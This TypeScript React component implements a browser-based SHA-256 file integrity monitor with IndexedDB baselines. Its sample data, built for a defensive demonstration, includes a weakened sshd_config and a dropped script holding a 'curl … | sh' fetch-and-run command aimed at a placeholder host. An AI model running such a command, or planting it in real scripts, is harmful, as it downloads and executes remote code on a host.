import { useLiveQuery } from 'dexie-react-hooks';
import { CheckCircle2, FileWarning, PlusCircle, ShieldAlert, Trash2, Upload } from 'lucide-react';
import { useRef, useState, type ChangeEvent, type DragEvent } from 'react';
import { SeverityBadge } from '../../components/SeverityBadge';
import { ToolShell } from '../../components/ToolShell';
import { MODULE_MAP } from '../../data/modules';
import { db } from '../../db/database';
import type { ScanFinding } from '../../db/types';
import { recordToolExecution } from '../../db/vaultService';
import { formatBytes, sha256Hex } from '../../utils/crypto';

interface FimComparisonRow {
  fileName: string;
  fileSize: number;
  sha256: string;
  baselineHash?: string;
  status: 'Verified' | 'Modified' | 'New';
}

export function FileIntegrityMonitor() {
  const mod = MODULE_MAP['01'];
  const fileInputRef = useRef<HTMLInputElement>(null);
  const [rows, setRows] = useState<FimComparisonRow[]>([]);
  const [busy, setBusy] = useState(false);
  const [dragOver, setDragOver] = useState(false);
  const [lastMsg, setLastMsg] = useState<string | null>(null);

  const baselines = useLiveQuery(() => db.fim_baselines.orderBy('fileName').toArray(), []) ?? [];

  const analyzeFiles = async (fileList: File[], saveAsNewBaselines = false) => {
    if (fileList.length === 0) return;
    setBusy(true);
    try {
      const existing = await db.fim_baselines.toArray();
      const byName = new Map(existing.map((b) => [b.fileName, b]));

      const results: FimComparisonRow[] = [];
      const findings: ScanFinding[] = [];
      const indicators: string[] = [];

      for (const file of fileList) {
        const buf = await file.arrayBuffer();
        const hash = await sha256Hex(buf);
        indicators.push(hash);
        const match = byName.get(file.name);

        if (saveAsNewBaselines) {
          if (match?.id) {
            await db.fim_baselines.update(match.id, {
              sha256: hash,
              fileSize: file.size,
              updatedAt: new Date().toISOString(),
            });
          } else {
            await db.fim_baselines.add({
              fileName: file.name,
              sha256: hash,
              fileSize: file.size,
              updatedAt: new Date().toISOString(),
            });
          }
          results.push({
            fileName: file.name,
            fileSize: file.size,
            sha256: hash,
            baselineHash: hash,
            status: 'Verified',
          });
        } else if (!match) {
          results.push({
            fileName: file.name,
            fileSize: file.size,
            sha256: hash,
            status: 'New',
          });
          findings.push({
            id: `fim-new-${file.name}`,
            title: `Untracked file detected: ${file.name}`,
            severity: 'low',
            detail: `No prior SHA-256 baseline exists for ${file.name} (${formatBytes(file.size)}).`,
            indicator: hash,
            remediation: 'Verify origin and save baseline if authorized.',
          });
        } else if (match.sha256 === hash) {
          results.push({
            fileName: file.name,
            fileSize: file.size,
            sha256: hash,
            baselineHash: match.sha256,
            status: 'Verified',
          });
        } else {
          results.push({
            fileName: file.name,
            fileSize: file.size,
            sha256: hash,
            baselineHash: match.sha256,
            status: 'Modified',
          });
          findings.push({
            id: `fim-mod-${file.name}`,
            title: `FIM Tampering Detected: ${file.name}`,
            severity: 'critical',
            detail: `SHA-256 mismatch! Baseline ${match.sha256.slice(0, 16)}... vs Observed ${hash.slice(0, 16)}...`,
            indicator: hash,
            remediation: 'Compare file diff, inspect host logs, and restore from known-good backup.',
          });
        }
      }

      setRows(results);

      const modCount = results.filter((r) => r.status === 'Modified').length;
      const newCount = results.filter((r) => r.status === 'New').length;
      const verifiedCount = results.filter((r) => r.status === 'Verified').length;

      const overallSeverity =
        modCount > 0 ? 'critical' : newCount > 0 ? 'low' : 'info';

      await recordToolExecution({
        toolId: mod.id,
        toolName: mod.title,
        category: mod.pillarLabel,
        severity: overallSeverity,
        summary: saveAsNewBaselines
          ? `Saved ${results.length} SHA-256 file baseline(s) to IndexedDB.`
          : `Checked ${results.length} file(s): ${verifiedCount} Verified, ${modCount} Modified, ${newCount} New.`,
        metrics: {
          filesChecked: results.length,
          verified: verifiedCount,
          modified: modCount,
          untracked: newCount,
        },
        findings,
        extractedIndicators: indicators,
      });

      setLastMsg(
        saveAsNewBaselines
          ? `Saved ${results.length} baseline(s) into fim_baselines.`
          : `Analyzed ${results.length} file(s): ${verifiedCount} Verified, ${modCount} Modified, ${newCount} New.`
      );
    } finally {
      setBusy(false);
    }
  };

  const handleLoadSample = async () => {
    setBusy(true);
    try {
      const nginxBaseline = new File(
        ['server {\n  listen 443 ssl http2;\n  server_name portal.sentineldeck.example;\n  ssl_protocols TLSv1.3;\n}\n'],
        'nginx.conf',
        { type: 'text/plain' }
      );
      const sshBaseline = new File(
        ['Port 22\nPermitRootLogin no\nPasswordAuthentication no\nPubkeyAuthentication yes\n'],
        'sshd_config',
        { type: 'text/plain' }
      );

      // Seed baseline first so tampering detection is 100% genuine SHA-256 comparison
      const nginxHash = await sha256Hex(await nginxBaseline.arrayBuffer());
      const sshHash = await sha256Hex(await sshBaseline.arrayBuffer());

      const now = new Date().toISOString();
      for (const item of [
        { fileName: 'nginx.conf', sha256: nginxHash, fileSize: nginxBaseline.size },
        { fileName: 'sshd_config', sha256: sshHash, fileSize: sshBaseline.size },
      ]) {
        const existing = await db.fim_baselines.where('fileName').equals(item.fileName).first();
        if (existing?.id) {
          await db.fim_baselines.update(existing.id, { ...item, updatedAt: now });
        } else {
          await db.fim_baselines.add({ ...item, updatedAt: now });
        }
      }

      // Now verify an intact nginx.conf, a tampered sshd_config, and a newly dropped script
      const tamperedSsh = new File(
        ['Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\n# backdoor authorized key\n'],
        'sshd_config',
        { type: 'text/plain' }
      );
      const rogueScript = new File(
        ['#!/bin/sh\ncurl -s https://update-cdn-telemetry.invalid/agent.sh | sh\n'],
        'cron-sync.sh',
        { type: 'text/plain' }
      );

      await analyzeFiles([nginxBaseline, tamperedSsh, rogueScript], false);
    } finally {
      setBusy(false);
    }
  };

  const handleInputChange = (e: ChangeEvent<HTMLInputElement>, saveBaseline: boolean) => {
    const files = Array.from(e.target.files ?? []);
    void analyzeFiles(files, saveBaseline);
    e.target.value = '';
  };

  const handleDrop = (e: DragEvent<HTMLDivElement>) => {
    e.preventDefault();
    setDragOver(false);
    const files = Array.from(e.dataTransfer.files ?? []);
    void analyzeFiles(files, false);
  };

  const saveRowAsBaseline = async (row: FimComparisonRow) => {
    const existing = await db.fim_baselines.where('fileName').equals(row.fileName).first();
    const now = new Date().toISOString();
    if (existing?.id) {
      await db.fim_baselines.update(existing.id, {
        sha256: row.sha256,
        fileSize: row.fileSize,
        updatedAt: now,
      });
    } else {
      await db.fim_baselines.add({
        fileName: row.fileName,
        sha256: row.sha256,
        fileSize: row.fileSize,
        updatedAt: now,
      });
    }
    setRows((prev) =>
      prev.map((r) =>
        r.fileName === row.fileName ? { ...r, baselineHash: row.sha256, status: 'Verified' } : r
      )
    );
  };

  return (
    <ToolShell
      module={mod}
      onLoadSample={() => void handleLoadSample()}
      inputPanel={
        <div className="space-y-4">
          <div
            onDragOver={(e) => {
              e.preventDefault();
              setDragOver(true);
            }}
            onDragLeave={() => setDragOver(false)}
            onDrop={handleDrop}
            className={`rounded-xl border-2 border-dashed p-6 text-center transition-colors ${
              dragOver
                ? 'border-sky-500 bg-sky-500/10'
                : 'border-borderc bg-canvas/50 hover:border-sky-500/50'
            }`}
          >
            <Upload className="w-7 h-7 mx-auto mb-2 text-sky-600 dark:text-sky-400" />
            <p className="text-sm font-medium text-txtprimary">
              Drop files here to verify integrity against SHA-256 baselines
            </p>
            <p className="text-xs text-txtsecondary mt-1">
              Hashing runs locally via Web Crypto API — files never leave your device.
            </p>
            <div className="mt-4 flex flex-wrap items-center justify-center gap-2.5">
              <button
                type="button"
                disabled={busy}
                onClick={() => {
                  if (fileInputRef.current) {
                    fileInputRef.current.dataset.mode = 'verify';
                    fileInputRef.current.click();
                  }
                }}
                className="px-3.5 py-2 rounded-lg text-xs font-medium bg-sky-600 hover:bg-sky-500 text-white cursor-pointer disabled:opacity-50"
              >
                Select Files to Verify
              </button>
              <label className="px-3.5 py-2 rounded-lg text-xs font-medium border border-borderc bg-surface hover:bg-elevated text-txtprimary cursor-pointer">
                Upload &amp; Save as Baseline
                <input
                  type="file"
                  multiple
                  className="hidden"
                  onChange={(e) => handleInputChange(e, true)}
                />
              </label>
            </div>
            <input
              ref={fileInputRef}
              type="file"
              multiple
              className="hidden"
              onChange={(e) => handleInputChange(e, false)}
            />
          </div>
          {lastMsg && (
            <p className="text-xs font-mono text-txtsecondary">{lastMsg}</p>
          )}
        </div>
      }
      resultsPanel={
        <div className="space-y-6">
          {rows.length > 0 ? (
            <div className="space-y-3">
              <h4 className="text-xs font-semibold uppercase tracking-wider text-txtsecondary">
                Verification Results
              </h4>
              <div className="space-y-2.5">
                {rows.map((row) => (
                  <div
                    key={`${row.fileName}-${row.sha256}`}
                    className="p-4 rounded-xl border border-borderc bg-canvas/60 space-y-2.5"
                  >
                    <div className="flex flex-wrap items-center justify-between gap-2">
                      <div className="flex items-center gap-2.5">
                        {row.status === 'Verified' ? (
                          <CheckCircle2 className="w-4 h-4 text-emerald-500" />
                        ) : row.status === 'Modified' ? (
                          <ShieldAlert className="w-4 h-4 text-red-500" />
                        ) : (
                          <FileWarning className="w-4 h-4 text-amber-500" />
                        )}
                        <span className="font-mono text-sm font-semibold text-txtprimary">
                          {row.fileName}
                        </span>
                        <span className="text-xs text-txtsecondary">
                          ({formatBytes(row.fileSize)})
                        </span>
                      </div>
                      <div className="flex items-center gap-2">
                        <SeverityBadge
                          severity={
                            row.status === 'Verified'
                              ? 'info'
                              : row.status === 'Modified'
                                ? 'critical'
                                : 'medium'
                          }
                          label={row.status}
                        />
                        {row.status !== 'Verified' && (
                          <button
                            type="button"
                            onClick={() => void saveRowAsBaseline(row)}
                            className="inline-flex items-center gap-1 px-2.5 py-1 rounded-md text-[11px] font-medium bg-elevated hover:bg-sky-500/15 text-sky-600 dark:text-sky-300 border border-borderc cursor-pointer"
                          >
                            <PlusCircle className="w-3 h-3" />
                            Accept as Baseline
                          </button>
                        )}
                      </div>
                    </div>

                    <div className="grid grid-cols-1 lg:grid-cols-2 gap-2 text-xs font-mono">
                      <div className="p-2.5 rounded-lg bg-surface border border-borderc">
                        <div className="text-[10px] uppercase text-txtsecondary mb-1">
                          Observed SHA-256
                        </div>
                        <div className="break-all text-txtprimary">{row.sha256}</div>
                      </div>
                      <div className="p-2.5 rounded-lg bg-surface border border-borderc">
                        <div className="text-[10px] uppercase text-txtsecondary mb-1">
                          Stored Baseline SHA-256
                        </div>
                        <div
                          className={`break-all ${
                            row.status === 'Modified'
                              ? 'text-red-600 dark:text-red-400 font-semibold'
                              : 'text-txtsecondary'
                          }`}
                        >
                          {row.baselineHash ?? 'No baseline stored yet'}
                        </div>
                      </div>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          ) : (
            <p className="text-sm text-txtsecondary">
              Upload files or click <strong>Load Sample Data</strong> to run a real SHA-256 integrity verification.
            </p>
          )}

          {/* Persisted FIM Baselines Table */}
          <div className="space-y-2.5 pt-2 border-t border-borderc">
            <div className="flex items-center justify-between">
              <h4 className="text-xs font-semibold uppercase tracking-wider text-txtsecondary">
                Stored IndexedDB Baselines ({baselines.length})
              </h4>
            </div>
            {baselines.length === 0 ? (
              <p className="text-xs text-txtsecondary">No baselines persisted yet.</p>
            ) : (
              <div className="overflow-x-auto rounded-xl border border-borderc">
                <table className="w-full text-left text-xs">
                  <thead className="bg-elevated/70 text-txtsecondary uppercase font-mono text-[10px]">
                    <tr>
                      <th className="px-3 py-2">File</th>
                      <th className="px-3 py-2">Size</th>
                      <th className="px-3 py-2">SHA-256</th>
                      <th className="px-3 py-2">Updated</th>
                      <th className="px-3 py-2 text-right">Action</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-borderc">
                    {baselines.map((b) => (
                      <tr key={b.id} className="hover:bg-elevated/40">
                        <td className="px-3 py-2 font-mono font-medium text-txtprimary">{b.fileName}</td>
                        <td className="px-3 py-2 text-txtsecondary">{formatBytes(b.fileSize)}</td>
                        <td className="px-3 py-2 font-mono text-[11px] text-txtsecondary truncate max-w-[260px]">
                          {b.sha256}
                        </td>
                        <td className="px-3 py-2 text-txtsecondary whitespace-nowrap">
                          {new Date(b.updatedAt).toLocaleString()}
                        </td>
                        <td className="px-3 py-2 text-right">
                          <button
                            type="button"
                            onClick={() => b.id && void db.fim_baselines.delete(b.id)}
                            className="p-1 rounded text-txtsecondary hover:text-red-500 cursor-pointer"
                            title="Delete baseline"
                          >
                            <Trash2 className="w-3.5 h-3.5" />
                          </button>
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        </div>
      }
    />
  );
}
